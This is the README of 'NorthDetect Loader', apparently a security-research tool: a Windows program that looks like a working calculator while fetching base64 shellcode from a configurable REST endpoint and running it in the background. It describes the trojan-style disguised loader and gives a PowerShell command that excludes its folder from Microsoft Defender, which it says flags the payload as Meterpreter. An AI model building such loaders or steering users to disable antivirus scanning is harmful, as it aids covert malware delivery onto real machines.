NorthDetect Loader 0.2.0
Windows Execution & Security Detection Research Tool

One Windows program, Kalkylator.exe. When it starts it opens a calculator
window that works: digits, the four operations, the display. At the same time
it asks a REST endpoint for its payload and runs it: Windows' own Calculator
opens in the background. When no endpoint answers, the demo payload that is in
the file runs instead, and Calculator opens all the same.

  Kalkylator.exe              the program
  endpoint.txt                the address it asks, one line
  Readme.txt                  this text
  SHA256SUMS                  the checksums of the first two files

THE PAYLOAD COMES FROM THE ENDPOINT ONLY WHEN THE ENDPOINT ANSWERS. That is
what the assignment is about, and the only way to see it is to start the
reference endpoint first.

The address is in endpoint.txt, next to the program. The program reads the
file at every start. Put any http:// or https:// address there that answers
with JSON:

  {"payload": "<shellcode in base64>"}

As shipped, the file holds http://127.0.0.1:8000/payload: the reference
endpoint on the same machine. For an endpoint on another machine, change the
line, for example to http://10.0.0.5:8000/payload. No new build is needed.
Without the file, the program asks the address it was built with. When the
address points at a machine that does not answer, Calculator comes a few
seconds later, when the program stops waiting.

To see the payload come from the endpoint:

1. Start the reference endpoint. It needs Python 3 and answers with the demo
   payload. On the same machine as the program, in a terminal:

     python endpoint_server.py

   Leave that window open. On another machine, give the address of that
   machine instead:

     python endpoint_server.py --host 10.0.0.5

2. Double-click Kalkylator.exe. Its calculator window opens.

3. Look at both windows. The endpoint's window shows a line for the request,
   127.0.0.1 GET /payload 200. Then Windows' own Calculator opens: that is the
   payload, shellcode fetched from the endpoint and run in the background.

Without that line the payload came from the file, not from the endpoint: check
the address in endpoint.txt and that the endpoint runs. The program itself says
nothing about which of the two ran.

Isolated lab environment only, or systems you have permission to test.

Microsoft Defender has found Trojan:Win64/Meterpreter.E in programs that hold
this demo payload, and removed them. This program holds it too. Add the folder
to Defender's exclusions before you unpack or run the files:

  Add-MpPreference -ExclusionPath C:\labb

Check the files against SHA256SUMS before you run them. Read more in the
project's documentation on GitHub. A Swedish README is there too (README.sv.md).
